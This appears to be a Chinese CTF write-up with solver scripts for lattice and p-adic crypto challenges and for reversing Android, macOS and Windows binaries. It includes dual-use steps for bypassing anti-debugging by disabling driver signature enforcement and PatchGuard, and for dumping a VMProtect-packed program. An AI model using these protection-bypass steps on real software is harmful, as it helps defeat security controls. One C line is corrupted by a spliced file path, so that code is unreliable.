3.恢复所有的$a_i$后，我们已经拥有了mcg的完整状态，即使如此，mcg的每一次随机数生成都伴随着一次随机的三选一，因此我们仍然需要去跟进mcg的输出。对于第二个part，我们调用三次Pepper函数，其在$q^{165}$下返回 $$ f(x)=c\prod_i(x-\text{root}_i)(x-\text{root}_i-q^{30})·\prod_{\text{root}∈sample(\text{roots},2)}(x-\text{root}-q^{40}) \mod q^{165} $$ 相比part1，本部分生成了一个在低指数下具有重根的式子。即使采用part1中的方法，我们也只能在$q^{30}$上求出对应的解，想要继续抬升，则又会受到导数等于$0$的限制。而$q$的大小为$30$bit，意味着我们无法采用爆破的方式去进行深搜。这样，我们只能采取在p-adic域上定义函数，以牺牲精度为代价求取一定范围上的解。对于本题，我们可以在$q^{135}$上恢复所有不在$sample(\text{roots},2)$中的元素的解。这样，我们也就变相得到了30组mcg生成随机数中的28组，其顺序未知。

4.由于在part2之前整个mcg类对我们而言已经透明，而求解得到的列表包含30组随机生成数中的28组，我们可以采用剪枝算法来确定生成顺序的唯一解。注意到剪枝过程中可能会出现多解，成功存在一定概率性，成功率大概为70%左右。

```
from Crypto.Util.number import *
from time import time
from pwn import *

def solvelemon(p, poly, e = 165):
 R.<x> = PolynomialRing(Zmod(p^e))

 poly = R(poly)
 def gcd(x, y):
 while True:
 x, y = y, x % y 
 if y == 0:
 return x

 for i in range(3):
 g = poly
 for j in range(3-i):
 g = diff(g)

 for j in gcd(poly,g).roots(multiplicities=False):
 ans = int(j)
 s = []
 for _ in range(165):
 s.append(int(ans % p))
 ans //= p

 if all([_ < 257 for _ in s[30:]]):
 return s[30:]
 poly //= (x-j)^(i+1)

def linearation(c):
 from tqdm import trange

 p, n = 257, 25
 R = PolynomialRing(GF(p),[f'x{i}' for i in range(n)])
 x = [i for i in R.gens()]+[1]

 dic = {}
 m = []
 v = []
 for i in trange(914):
 f = prod(sum(c[i:i+n][j]^d*x[j] for j in range(n))-c[i+n] for d in range(1,4))
 for d1 in range(n+1):
 vr, term = 0, x[d1]
 g = f*term
 coes, mons = g.coefficients(), g.monomials()
 mr = [0 for i in range(23750)]
 for mon,coe in zip(mons,coes):
 if mon == 1:
 vr = -coe
 continue
 if mon not in dic.keys():
 dic[mon] = len(dic)
 mr[dic[mon]] = coe
 m.append(mr)
 v.append(vr)

 v = matrix(v)
 al = matrix(GF(p),m).T.solve_left(v).list()
 a = []
 for i in x[:-1]:
 a.append(al[dic[i]])
 return a

def solvepepper(poly, e = 165):
 R.<x> = PolynomialRing(Zmod(p^e))
 f = R(poly)

 Qpp = Qp(p, prec=e)
 R.<x> = PolynomialRing(Qpp)
 re = R(f).roots()

 nexts = []
 for i in re:
 ans = eval(str(i[0]).split('O')[0][:-3].replace('^','**'))
 if ans.bit_length() > 4000:
 nexts.append(int(ans%p^135)//p^134)
 return nexts[::2]

def guess(s, a, nexts, label):
 global ans
 if nexts == [-1]*25:
 ans = s
 print(1)
 nc = [sum(s[i] ^ d * a[i] for i in range(30)) % 257 for d in range(1, 4)]
 for i in nc:
 if i in nexts:
 nexts1 = deepcopy(nexts)
 nexts1[nexts1.index(i)] = -1
 guess([i]+s, a, nexts1, label)
 else:
 if label < 5:
 guess([i]+s, a, nexts, label+1)

from pwn import *
context.log_level = 'error'

p = 27658548947
re = remote('',)

re.recvuntil(b'Injection!\r\n')
s = []
for i in range(7):
 s += solvelemon(p,eval(re.recvline()))
print(s)
a = linearation(s)[::-1]
s = s[-25:][::-1]

re.recvuntil(b'Ignition!\r\n')
for i in range(3):
 nexts = solvepepper(eval(re.recvline()))
 global ans
 ans = []
 guess(s,a,nexts,0)
 s = ans[:25]

re.recvuntil(b'> ')
re.sendline(str(s)[1:-1].encode())
print(re.recvline())
print(re.recvline())
```

### LW3

#### overview

题目为如下LWE实例： $$ b_{m\times1} = A_{m\times n}s_{n\times1} + e_{m\times1} \quad(mod \;p) $$ 其中$(m,n)=(90,64)$，与一般的LWE不同的是，题目的$e$取值仅在三个固定值中随机选择，而这三个固定值均为$GF(p)$下的随机数。

需要求解出私钥$s$，从而解AES得到flag。

#### method 1

按之前的题的经验(如easy_mod，0CTF的signin，以及今年刚出的HITCON的BabyLWE等)，由于本题给出了$e$的取值范围$E$，所以或许可以找到某种线性变换，使得$E$能映射为一个新取值范围$E'$，而这个新的$E'$三个值都较小，从而利于规约。但本题的$E$是纯随机取值，所以存在线性变换使得三个值都变小的概率极小。这一点可以用如下的格的思路验证：

我们的目的是找到一个线性变换： $$ E'=kE+t(1,1,1) \quad(mod\;p) $$ 这个线性变换：

$E'$较小

$k, t$未知

可以看出这其实就是格干的事情，较小的$E'$就是我们要规约出来的值，为此构造如下格： $$ (k, t, r_1,r_2,r_3)\left(\begin{matrix}E_1&E_2&E_3\\1&1&1\\p\\&p\\&&p\end{matrix}\right)=(E'_1,E'_2,E'_3) $$ 规约出来的结果其实也就是理论能找到的最短的$E'$了，代码及结果如下：

```
L = block_matrix(ZZ, [
 [Matrix(ZZ, E)],
 [Matrix(ZZ, [1]*len(E))],
 [p]
])
E_ = L.LLL()[3]
k, t = Matrix(Zmod(p), L).solve_left(E_)[:2]
assert k*vector(GF(p), E) + t*vector(GF(p), [1,1,1]) == vector(GF(p), E_)

print(E_)
```

```
(-298, 582, -285)
```

可以看出得到的$E'$显然不够短，规约不了，所以需要改变策略。

#### method 2

由于向量$e$的每一个值都只会是$E$的其中一个，因此可以考虑另一种线性变换： $$ e_{m\times 1} = K_{m\times 3}E_{3\times 1} $$ 其中$K$是一个01矩阵，代入回LWE的式子里得到： $$ b = As + KE $$ 这个式子里：

$A, b, E$已知

$s, K$未知

而之所以要如此表示，是因为 这样的01矩阵其实正是我们需要的小量 ，并且这个式子没有非线性项，我们是有机会规约出$K$来的，而规约出$K$其实也就意味着得到了$e$，也就等于得到了私钥$s$。

我们知道，$A$的每一行其实都是一个关于$s$的方程，只是这个方程是带error的，$e$中的每一个值对应$K$中的一行，也就是三个变量。也就是在上述展开方式的视角下，整个LWE式子其实对应了$n+3m$个变量：

$s$对应$n$个变量

$K$对应$3m$个变量

也就是说这实际上是一个$m$个方程，$n+3m$个变量的线性系统。直接求解的话，这个系统显然是欠定的，然而我们拥有一个重要的额外信息：其中$3m$个变量是01。那么接下来的事情就很简单，我们可以利用$m$个方程把$s$全部消掉(也就是把$s$全部用$K$对应的变量来表示)，然后我们就可以得到只关于$3m$个01变量的多个线性等式，这就使得整个式子有规约的机会了。

这其实也就是之前分析过的primal attack的优化版本的本质

这其实也就是之前分析过的primal attack的优化版本的本质

然而实际上手会发现这样依然找不到目标向量，所以还需要优化。

优化基于上述分析中忽略掉的一点：$K$不仅是01矩阵，他有着更强的性质：

$K$的每一行只可能是如下三个向量中的一个：$(1,0,0),(0,1,0),(0,0,1)$

对于这样的$K$，每一行可以从3个变量降维到2两个变量，方式如下：

由于对$K$的每一行$(x,y,z)$有： $$ (x,y,z) = (1,0,0) $$ $$ or \quad (x,y,z) = (0,1,0) $$ $$ or \quad (x,y,z) = (0,0,1) $$ $$ e = (x,y,z)E = xE_0 + yE_1 + zE_2 $$ 可以提取出一个公共的向量$(1,0,0)$： $$ (x, y, z) = (1, 0, 0) + r(-1, 1, 0) + s(-1, 0, 1) $$ 也就是： $$ x = 1 - r - s $$ $$ y = r $$ $$ z = s $$ 得到： $$ e = (1-r-s)E_0 + rE_1 + sE_2 $$

由于对$K$的每一行$(x,y,z)$有： $$ (x,y,z) = (1,0,0) $$

$$ or \quad (x,y,z) = (0,1,0) $$

$$ or \quad (x,y,z) = (0,0,1) $$

$$ e = (x,y,z)E = xE_0 + yE_1 + zE_2 $$

可以提取出一个公共的向量$(1,0,0)$： $$ (x, y, z) = (1, 0, 0) + r(-1, 1, 0) + s(-1, 0, 1) $$ 也就是： $$ x = 1 - r - s $$

$$ y = r $$

$$ z = s $$

得到： $$ e = (1-r-s)E_0 + rE_1 + sE_2 $$

可以发现此时$r,s$依然是01变量，并且只用这两个变量就可以表示$K$每一行的三种状态，这就是降维的含义。

这个思想在SEKAICTF2023的noisier-crc以及NKCTF2024的EZ-random都有出现过

这个思想在SEKAICTF2023的noisier-crc以及NKCTF2024的EZ-random都有出现过

所以实际上我们要规约的仅有$2m$个01变量，就友好很多，但实际上这样直接LLL和BKZ似乎还是规约不出来。

最后一步需要点黑科技，stage2规约不出来是因为LLL或BKZ算法都是近似算法，受规约能力的限制，找不到我们需要的SVP。而格的维数仅有$2m+1$，因此可以在有限的时间内使用精确SVP查找算法、或者是效率更高的格基规约算法实现来找到需要的目标向量，这里使用的是blaster :)

找到SVP后也就等价于找到了$K$，也就找到了$e$，也就找到了$s$，就可以解出flag了。

这个思路显著的优点在于目标向量完全不依赖$p$，并且由于规约的永远是01向量，因此$p$的值越大反而越利于格规约。

### LW5

相比于上一题的LW3，本题实际上是一个tradeoff：

check 函数ban掉了能直接线性映射到较短的error

如果依然采用上一题的二进制展开，即使降维之后格也有$4m+1$维，不可行

而回顾这两种方法其实能找到一种共性：都是找到一个基$g$，使得其能够用较小的系数线性表示出所有可能的error。

比如对于直接的线性映射，可以写为： $$ X_{5,1}\mathbf{g}_{1,1} + t\cdot \mathbf{1} = \mathbf{e}_{5,1} $$ 这里的$X$矩阵实际也就是$\mathbf{e}$经线性映射能达到的最小的$\mathbf{e}'$。

而对于二进制展开(不利用仿射子空间降维)，可以写为： $$ \begin{cases} X_{5,5}\mathbf{g}_{5,1} + t\cdot \mathbf{1} = \mathbf{e}_{5,1} \\ t = 0 \end{cases} $$ 此时$X$矩阵即为每一行有且仅有一个1的01矩阵。

而利用仿射子空间降维后的二进制展开则可以写为： $$ \begin{cases} X_{5,4}\mathbf{g}_{4,1} + t\cdot \mathbf{1} = \mathbf{e}_{5,1} \\ t = e_1 \end{cases} $$

此时$X$的每一行分别为$(0,0,0,0),(1,0,0,0),(0,1,0,0),(0,0,1,0),(0,0,0,1)$。

所以，当线性映射界不够而二进制展开格维数又过大时，可以考虑找一组相对来说维数较小、分量值也较小的基$\mathbf{g}$，从而尽量辅助最后的规约。当给定error时，这样的基可以用正交格的方法去找到；而本题则更简单，由于$\mathbf{e}$能自定义输入，因此只需要自行构造一个小$X$矩阵，并随机生成$\mathbf{g}$直至满足题目对于$\mathbf{e}$的限制即可。

此后的展开过程和LW3就完全一样了，同样在最后需要用到blaster或g6k来帮助找到短向量。

## Reverse

### Want2BecomeMagicalGirl

题目拥有两个frida检测点，一个在Java层，一个在flutter层，Java层检测Frida端口，flutter检测Java层是否被hook。 题目还有一个简单加壳考点，我姑且就叫他抽取壳吧（因为只有抽取壳这名字比较合适），nativeadd里.init_array有一段程序实现了自hook,分别hook了libart.so的 art::interpreter::DoCall<false,false>(art::ClassLinker *this) 和 art::OatHeader::IsDebuggable(art::OatHeader *__hidden this) 至于为什么hook这两个函数，我以后可以出一篇文章分享一下。 hook将会修改xxtea执行的流程，这部分逆向可能比较困难，我推荐的解题方法是smali trace。 因为大部分比赛都未见过此类型的安卓题目，我很难判断题目的难度等级，也许有部分被一把梭了也不一定，因此把题目归为中等正合适。 具体程序执行流程是：Flutter输入->加载libnative.so->修改字节码->判断libart.so指定位置有没有被修改->魔改aes加密->魔改Java加密->Flutter判断密文。 出题目时为了绕过release版本的运行走oat编译致使无法hook的情况，我花了很多时间读libart源码，转眼就到了ddl，实在没时间完善详细逆向的wp,在这给各位看wp的师傅致歉orz。 在Flutter层只有一个aes加密，很常规地魔改了sbox以及_addRoundKey()和_mixColumns()的执行顺序。 在Java层魔改了xxtea的执行流程把所有 << 变为了 >> ，同时还魔改了轮加密轮数改为 rounds = 6 + 52 * n 。 以下是解题脚本：

```
#include <inttypes.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

// base64 加密
char base64[65] =
 "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

int decodeBase64(char *str, int len, char **in) {

 char ascill[129];
 int k = 0;
 for (int i = 0; i < 64; i++) {
 ascill[base64[i]] = k++;
 }
 int decodeStrlen = len / 4 * 3 + 1;
 char *decodeStr = (char *)malloc(sizeof(char) * decodeStrlen);
 k = 0;
 for (int i = 0; i < len; i++) {
 decodeStr[k++] = (ascill[str[i]] << 2) | (ascill[str[++i]] >> 4);
 if (str[i + 1] == '=') {
 break;
 }
 decodeStr[k++] = (ascill[str[i]] << 4) | (ascill[str[++i]] >> 2);
 if (str[i + 1] == '=') {
 break;
 }
 decodeStr[k++] = (ascill[str[i]] << 6) | (ascill[str[++i]]);
 }
 decodeStr[k] = '\0';
 *in = decodeStr;
 return k;
}
#define _CRT_SECURE_NO_WARNINGS
#include <stdio.h>
void AddRoundKey(unsigned char *plaintext,
 unsigned char *CipherKey) 
{
 for (int j = 0; j < 16; j++)
 plaintext[j] = plaintext[j] ^ CipherKey[j];
}
void SubBytes(unsigned char *plaintext, unsigned char *plaintextencrypt,
 int count) 
{
 unsigned int row, column;
 unsigned char Sbox[16][16] = {
 0x20, 0x7b, 0x18, 0xa7, 0x42, 0x44, 0xd7, 0x4a, 0xcd, 0x32, 0xd1, 0xec,
 0xf3, 0x81, 0xa5, 0x89, 0x0e, 0x91, 0x4b, 0xf0, 0xe9, 0x5d, 0x8d, 0xf5,
 0x46, 0xfc, 0x31, 0x36, 0xb6, 0xac, 0x9b, 0xb9, 0x26, 0x09, 0xe6, 0x40,
 0xd4, 0xb0, 0x51, 0x4f, 0x9c, 0x3e, 0xe7, 0x79, 0x30, 0x88, 0xb1, 0x3c,
 0x7a, 0x5c, 0xd3, 0x14, 0x5a, 0xab, 0x56, 0xc0, 0x04, 0x29, 0xd0, 0x3b,
 0x1f, 0xf9, 0xa3, 0x57, 0x00, 0x8a, 0x84, 0x16, 0xf4, 0x1a, 0xea, 0x64,
 0xa6, 0xd6, 0x2e, 0xbe, 0x2f, 0x17, 0xc4, 0xe0, 0x1e, 0x02, 0x3a, 0x22,
 0x8f, 0x9f, 0xcb, 0xa8, 0x2c, 0x67, 0x34, 0x25, 0xd5, 0xff, 0xef, 0xf6,
 0xe2, 0xaa, 0xd9, 0x72, 0xfe, 0xce, 0xa1, 0x78, 0x85, 0x96, 0x2a, 0x77,
 0xca, 0xc1, 0x37, 0x74, 0xa2, 0x5e, 0x6c, 0xfd, 0xb8, 0x4d, 0x7d, 0x70,
 0xb3, 0xdd, 0xcf, 0x71, 0x73, 0x61, 0xf8, 0x19, 0x48, 0xe3, 0x63, 0x33,
 0x3d, 0x15, 0xae, 0x98, 0xe5, 0x80, 0xbd, 0xbc, 0x82, 0xc6, 0x94, 0x01,
 0xe4, 0xde, 0x06, 0x50, 0x95, 0xdf, 0x47, 0xf7, 0x90, 0x8b, 0x45, 0x9a,
 0x6e, 0x07, 0xad, 0x1c, 0x35, 0x83, 0x68, 0x03, 0x6f, 0x5b, 0xb7, 0xfb,
 0x1d, 0xc5, 0x10, 0x7c, 0xd8, 0x6a, 0xcc, 0x69, 0x8e, 0x24, 0x4c, 0x39,
 0xb4, 0xa0, 0x0b, 0x52, 0xe8, 0xa9, 0xb2, 0x8c, 0x0a, 0xbf, 0x28, 0x86,
 0x6d, 0xaf, 0xda, 0x41, 0xfa, 0x75, 0xb5, 0x43, 0xc3, 0x60, 0x62, 0x2b,
 0x55, 0xf2, 0x9e, 0x2d, 0x12, 0x23, 0x0d, 0xdb, 0x6b, 0xc7, 0x38, 0x7f,
 0x5f, 0x97, 0x08, 0xed, 0xe1, 0xbb, 0xee, 0x9d, 0xd2, 0x92, 0x49, 0x3f,
 0xdc, 0x58, 0x87, 0xc2, 0xba, 0x99, 0xc9, 0x4e, 0xf1, 0x21, 0xeb, 0x13,
 0x65, 0x59, 0x76, 0x0c, 0xc8, 0x05, 0xa4, 0x54, 0x93, 0x1b, 0x66, 0x11,
 0x27, 0x53, 0x7e, 0x0f};
 for (int i = 0; i < count; i++) {
 row = (plaintext[i] & 0xF0) >> 4;
 column = plaintext[i] & 0x0F;
 plaintextencrypt[i] = Sbox[row][column];
 }
}
void SubBytesRe(unsigned char *plaintext, unsigned char *plaintextencrypt,
 int count) 
{
 unsigned int row, column;
 unsigned char Sbox[16][16] = {
 0x40, 0x8f, 0x51, 0xa3, 0x38, 0xf5, 0x92, 0x9d, 0xda, 0x21, 0xbc, 0xb6,
 0xf3, 0xd2, 0x10, 0xff, 0xaa, 0xfb, 0xd0, 0xef, 0x33, 0x85, 0x43, 0x4d,
 0x02, 0x7f, 0x45, 0xf9, 0x9f, 0xa8, 0x50, 0x3c, 0x00, 0xed, 0x53, 0xd1,
 0xb1, 0x5b, 0x20, 0xfc, 0xbe, 0x39, 0x6a, 0xcb, 0x58, 0xcf, 0x4a, 0x4c,
 0x2c, 0x1a, 0x09, 0x83, 0x5a, 0xa0, 0x1b, 0x6e, 0xd6, 0xb3, 0x52, 0x3b,
 0x2f, 0x84, 0x29, 0xe3, 0x23, 0xc3, 0x04, 0xc7, 0x05, 0x9a, 0x18, 0x96,
 0x80, 0xe2, 0x07, 0x12, 0xb2, 0x75, 0xeb, 0x27, 0x93, 0x26, 0xb7, 0xfd,
 0xf7, 0xcc, 0x36, 0x3f, 0xe5, 0xf1, 0x34, 0xa5, 0x31, 0x15, 0x71, 0xd8,
 0xc9, 0x7d, 0xca, 0x82, 0x47, 0xf0, 0xfa, 0x59, 0xa2, 0xaf, 0xad, 0xd4,
 0x72, 0xc0, 0x9c, 0xa4, 0x77, 0x7b, 0x63, 0x7c, 0x6f, 0xc5, 0xf2, 0x6b,
 0x67, 0x2b, 0x30, 0x01, 0xab, 0x76, 0xfe, 0xd7, 0x89, 0x0d, 0x8c, 0xa1,
 0x42, 0x68, 0xbf, 0xe6, 0x2d, 0x0f, 0x41, 0x99, 0xbb, 0x16, 0xb0, 0x54,
 0x98, 0x11, 0xe1, 0xf8, 0x8e, 0x94, 0x69, 0xd9, 0x87, 0xe9, 0x9b, 0x1e,
 0x28, 0xdf, 0xce, 0x55, 0xb5, 0x66, 0x70, 0x3e, 0xf6, 0x0e, 0x48, 0x03,
 0x57, 0xb9, 0x61, 0x35, 0x1d, 0x9e, 0x86, 0xc1, 0x25, 0x2e, 0xba, 0x78,
 0xb4, 0xc6, 0x1c, 0xa6, 0x74, 0x1f, 0xe8, 0xdd, 0x8b, 0x8a, 0x4b, 0xbd,
 0x37, 0x6d, 0xe7, 0xc8, 0x4e, 0xa9, 0x8d, 0xd5, 0xf4, 0xea, 0x6c, 0x56,
 0xae, 0x08, 0x65, 0x7a, 0x3a, 0x0a, 0xe0, 0x32, 0x24, 0x5c, 0x49, 0x06,
 0xac, 0x62, 0xc2, 0xd3, 0xe4, 0x79, 0x91, 0x95, 0x4f, 0xdc, 0x60, 0x81,
 0x90, 0x88, 0x22, 0x2a, 0xb8, 0x14, 0x46, 0xee, 0x0b, 0xdb, 0xde, 0x5e,
 0x13, 0xec, 0xcd, 0x0c, 0x44, 0x17, 0x5f, 0x97, 0x7e, 0x3d, 0xc4, 0xa7,
 0x19, 0x73, 0x64, 0x5d,
 };
 for (int i = 0; i < count; i++) {
 row = (plaintext[i] & 0xF0) >> 4;
 column = plaintext[i] & 0x0F;
 plaintextencrypt[i] = Sbox[row][column];
 }
}
void ShiftRowsRe(unsigned char *plaintextencrypt) 
{
 unsigned char temp = 0;
 for (int i = 0; i < 4; i++) 
 {
 for (int j = 0; j < 4 - i; j++) 
 {
 temp = plaintextencrypt[i];
 for (int k = 0; k < 4; k++)
 plaintextencrypt[i + 4 * k] = plaintextencrypt[i + 4 * (k + 1)];
 plaintextencrypt[i + 12] = temp;
 }
 }
}
void ShiftRows(unsigned char *plaintextencrypt) 
{
 unsigned char temp = 0;
 for (int i = 0; i < 4; i++) 
 {
 for (int j = 0; j < i; j++) 
 {
 temp = plaintextencrypt[i];
 for (int k = 0; k < 4; k++)
 plaintextencrypt[i + 4 * k] = plaintextencrypt[i + 4 * (k + 1)];
 plaintextencrypt[i + 12] = temp;
 }
 }
}
unsigned char Mult2(unsigned char num) 
{
 unsigned char temp = num << 1;
 if ((num >> 7) & 0x01)
 temp = temp ^ 27;
 return temp;
}
unsigned char Mult3(unsigned char num) { return Mult2(num) ^ num; }
void MixColumns(unsigned char *plaintextencrypt,
 unsigned char *plaintextcrypt) {
 int i;
 for (i = 0; i < 4; i++)
 plaintextcrypt[4 * i] =
 Mult2(plaintextencrypt[4 * i]) ^ Mult3(plaintextencrypt[4 * i + 1]) ^
 plaintextencrypt[4 * i + 2] ^ plaintextencrypt[4 * i + 3];
 for (i = 0; i < 4; i++)
 plaintextcrypt[4 * i + 1] =
 plaintextencrypt[4 * i] ^ Mult2(plaintextencrypt[4 * i + 1]) ^
 Mult3(plaintextencrypt[4 * i + 2]) ^ plaintextencrypt[4 * i + 3];
 for (i = 0; i < 4; i++)
 plaintextcrypt[4 * i + 2] =
 plaintextencryp/home/pangbai/magical_girl/native_add/src/native_add.h4 * i] ^ plaintextencrypt[4 * i + 1] ^
 Mult2(plaintextencrypt[4 * i + 2]) ^ Mult3(plaintextencrypt[4 * i + 3]);
 for (i = 0; i < 4; i++)
 plaintextcrypt[4 * i + 3] =
 Mult3(plaintextencrypt[4 * i]) ^ plaintextencrypt[4 * i + 1] ^
 plaintextencrypt[4 * i + 2] ^ Mult2(plaintextencrypt[4 * i + 3]);
}

#define xtime(x) ((x << 1) ^ (((x >> 7) & 1) * 0x1b))
#define Multiply(x, y) \
 (((y & 1) * x) ^ ((y >> 1 & 1) * xtime(x)) ^ \
 ((y >> 2 & 1) * xtime(xtime(x))) ^ \
 ((y >> 3 & 1) * xtime(xtime(xtime(x)))) ^ \
 ((y >> 4 & 1) * xtime(xtime(xtime(xtime(x))))))
void MixColumnsRe(unsigned char *state) {

 unsigned char a, b, c, d;
 for (int i = 0; i < 4; i++) {
 a = state[4 * i];
 b = state[4 * i + 1];
 c = state[4 * i + 2];
 d = state[4 * i + 3];
 state[4 * i] = Multiply(a, 0x0e) ^ Multiply(b, 0x0b) ^ Multiply(c, 0x0d) ^
 Multiply(d, 0x09);
 state[4 * i + 1] = Multiply(a, 0x09) ^ Multiply(b, 0x0e) ^
 Multiply(c, 0x0b) ^ Multiply(d, 0x0d);
 state[4 * i + 2] = Multiply(a, 0x0d) ^ Multiply(b, 0x09) ^
 Multiply(c, 0x0e) ^ Multiply(d, 0x0b);
 state[4 * i + 3] = Multiply(a, 0x0b) ^ Multiply(b, 0x0d) ^
 Multiply(c, 0x09) ^ Multiply(d, 0x0e);
 }
}
int CharToWord(unsigned char *character, int first) 
{
 return (((int)character[first] & 0x000000ff) << 24) |
 (((int)character[first + 1] & 0x000000ff) << 16) |
 (((int)character[first + 2] & 0x000000ff) << 8) |
 ((int)character[first + 3] & 0x000000ff);
}
void WordToChar(unsigned int word, unsigned char *character)
{
 for (int i = 0; i < 4; character[i++] = (word >> (8 * (3 - i))) & 0xFF)
 ;
}
void ExtendCipherKey(unsigned int *CipherKey_word, int round)
{
 unsigned char CipherKeyChar[4] = {0}, CipherKeyCharEncrypt[4] = {0};
 unsigned int Rcon[10] = {0x01000000, 0x02000000, 0x04000000, 0x08000000,
 0x10000000, 0x20000000, 0x40000000, 0x80000000,
 0x1B000000, 0x36000000}; 
 for (int i = 4; i < 8; i++) {
 if (!(i % 4)) {
 WordToChar((CipherKey_word[i - 1] >> 24) | (CipherKey_word[i - 1] << 8),
 CipherKeyChar);
 SubBytes(CipherKeyChar, CipherKeyCharEncrypt, 4);
 CipherKey_word[i] = CipherKey_word[i - 4] ^
 CharToWord(CipherKeyCharEncrypt, 0) ^ Rcon[round];
 } else
 CipherKey_word[i] = CipherKey_word[i - 4] ^ CipherKey_word[i - 1];
 }
}
#include <stdint.h>
#define DELTA 0x9e3779b9
#define MX \
 (((z >> 5 ^ y >> 2) + (y >> 3 ^ z >> 4)) ^ \
 ((sum ^ y) + (key[(p & 3) ^ e] ^ z)))
void btea(uint32_t *v, int n, uint32_t const key[4]) {

 uint32_t y, z, sum;
 unsigned p, rounds, e;
 for (int i = 0; i < n; i++) {
 printf("v:%d\n", v[i]);
 }
 for (int i = 0; i < 4; i++) {
 printf("k:%d\n", key[i]);
 }
 if (n > 1)
 /* Coding Part */
 {
 rounds = 6 + 52 * n;
 sum = 0;
 z = v[n - 1];
 do {
 sum += DELTA;
 e = (sum >> 2) & 3;
 for (p = 0; p < n - 1; p++) {
 y = v[p + 1];
 z = v[p] += MX;
 printf("z:%d\n", MX);
 }
 y = v[0];
 z = v[n - 1] += MX;

 } while (--rounds);
 } else if (n < -1)
 /* Decoding Part */
 {
 n = -n;
 rounds = 6 + 52 * n;
 sum = rounds * DELTA;
 y = v[0];
 do {
 e = (sum >> 2) & 3;
 for (p = n - 1; p > 0; p--) {
 z = v[p - 1];
 y = v[p] -= MX;
 }
 z = v[n - 1];
 y = v[0] -= MX;
 sum -= DELTA;
 } while (--rounds);
 }
}
void decAES(unsigned char *PlainText) {
 int i = 0, k;
 unsigned char CipherKey[16] = {122, 37, 197, 36, 198, 51, 76, 48,
 243, 98, 175, 172, 63, 35, 3, 213},
 CipherKey1[16] = {122, 37, 197, 36, 198, 51, 76, 48,
 243, 98, 175, 172, 63, 35, 3, 213},
 PlainText1[16] = {0};
 memcpy(PlainText1, PlainText, 16);

 unsigned int CipherKey_word[44] = {0};
 for (i = 0; i < 4; CipherKey_word[i++] = CharToWord(CipherKey, 4 * i))
 ;
 for (int i = 0; i < 10; i++) {
 ExtendCipherKey(CipherKey_word + 4 * i, i); 
 for (k = 0; k < 4;
 WordToChar(CipherKey_word[k + 4 * (i + 1)], CipherKey + 4 * k), k++)
 ;
 }

 AddRoundKey(PlainText1, CipherKey);

 for (i = 0; i < 9; i++) {
 SubBytesRe(PlainText1, PlainText, 16); 
 for (k = 0; k < 4;
 WordToChar(CipherKey_word[k + 40 - 4 * (i + 1)], CipherKey + 4 * k),
 k++)
 ; 

 ShiftRowsRe(PlainText); 
 MixColumnsRe(PlainText); 
 AddRoundKey(PlainText, CipherKey); 

 for (k = 0; k < 16; PlainText1[k] = PlainText[k], k++)
 ;
 }
 ShiftRowsRe(PlainText); 
 SubBytesRe(PlainText, PlainText1, 16);
 AddRoundKey(PlainText1, CipherKey1);
 memcpy(PlainText, PlainText1, 16);
}
int hexToChar(const char *hex, unsigned char *output) {
 size_t len = strlen(hex);
 if (len % 2 != 0) {
 return -1;
 }

 for (size_t i = 0; i < len; i += 2) {
 sscanf(hex + i, "%2hhx", &output[i / 2]);
 }

 return len / 2;
}
unsigned char key[16] = "16929";
unsigned char mm[] =
 "8sAFX45zT7uc0vSUyFNNly1h/d5zTt89tV3kcVr5P5n7lRKPyYtxg31zYNB2lPV0c5nf/x2/"
 "IK94XV9Ufs9XfaDG5IXxMlZy+Z2nE+ZZRFBSpMoKzQXfUq2TSjJJfQxV";

int main() {

 char *mm2;

 int len = decodeBase64(mm, strlen(mm), &mm2);

 printf("base64decode len: %d\n", strlen(mm2));

 printf("xxtea block: %d\n", -((len >> 2) + ((len & 3) != 0)));
 btea((uint32_t *)mm2, -((len >> 2) + ((len & 3) != 0)), (uint32_t *)key);
 printf("xxtea decode: %s \n",mm2);
 unsigned char mm3[100] = {};
 int len2 = strlen(mm2) / 2;
 hexToChar(mm2, mm3);
 for (int i = 0; i < len2; i += 16) {
 decAES(&mm3[i]);
 }

 puts(mm3);
}
```

### catfriend

打开题目还是很简单的，只有28个函数，但是Macos操作系统，增加了难度

只有一个chacha20算法，但是进行了魔改，轮数、还有QR函数，xor使用VM实现，VM也不难。考察对Chacha20算法的理解，也希望选手可以学习一种新的算法，RC4已经考烂了。反调试是很简单的ptrace，混淆也easy。

解密脚本其实可以参考加密的过程，因为加密和解密都是差不多的算法，跑一遍就出来啦。

```
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include "chacha20.h"

int hex2bin(const char *hex, uint8_t *out, size_t maxlen) {
 size_t len = strlen(hex);
 size_t i;
 for (i = 0; i < len / 2 && i < maxlen; i++) {
 sscanf(hex + 2*i, "%2hhx", &out[i]);
 }
 return i;
}

int main() {
 const char *hex_cipher = "574d4354467b35613365386632622d316337642d346136662d623839652d3064336332663161346235637d";
 uint8_t cipher[64] = {0};
 size_t cipher_len = hex2bin(hex_cipher, cipher, sizeof(cipher));

 // 密钥和 nonce 全 0
 uint8_t key[32] = {0};
 uint8_t nonce[12] = {0};
 uint64_t counter = 0;

 struct chacha20_context ctx;
 chacha20_init_context(&ctx, key, nonce, counter);
 chacha20_xor(&ctx, cipher, cipher_len);

 printf("解密结果: %s\n", cipher);
 return 0;
}
```

### appfriend

Java层入口定位

发现是native 逆向，解包分析so

看到是sm4

绕过检测（在init段）

提取秘钥

```
01 23 45 67 89 ab cd ef,fe dc ba 98 76 54 32 10
```

提取密文

```
db e9 8e 0a d4 7e d6 58 74 1c d3 8e f8 59 59 85 81 77 d9 f3 a8 f9 0f 24 cf e1 4f d1 1a 31 3b 72 00 2a 8a 4e fa 86 3c ca d0 24 ac 03 00 bb 40 d2
```

进行解密

### VideoPlayer

#### 反调试处理+VMP脱壳Dump

这边反调试使用TitanHide驱动，Github可以搜索到相关项目，运行TitanHide.sys需要配置环境。

使用VKD工具的target64中的vminstall在虚拟机中运行安装，会多出来一个引导启动，重启电脑选择新的引导启动就可以，他会进入内核调试模式，禁止驱动强制签名以及关闭PG，也就可以让我们加载titanhide驱动。

运行titanhide.sys，将titanhide的dbg相关插件文件放入dbg的plugins文件夹中，运行dbg即可调试VMP程序。

运行软件，CE附加，调试选项选择Veh debugger，即可直接调试VMP保护的程序。

断点 GetSystemTimeAsFileTime ，运行，第二次断下后，栈的第二个返回地址就是OEP，这也是exe程序VMP寻找OEP的通法。

OEP:

RIP修改到OEP，使用Scylla插件Dump程序。

#### 主流程分析

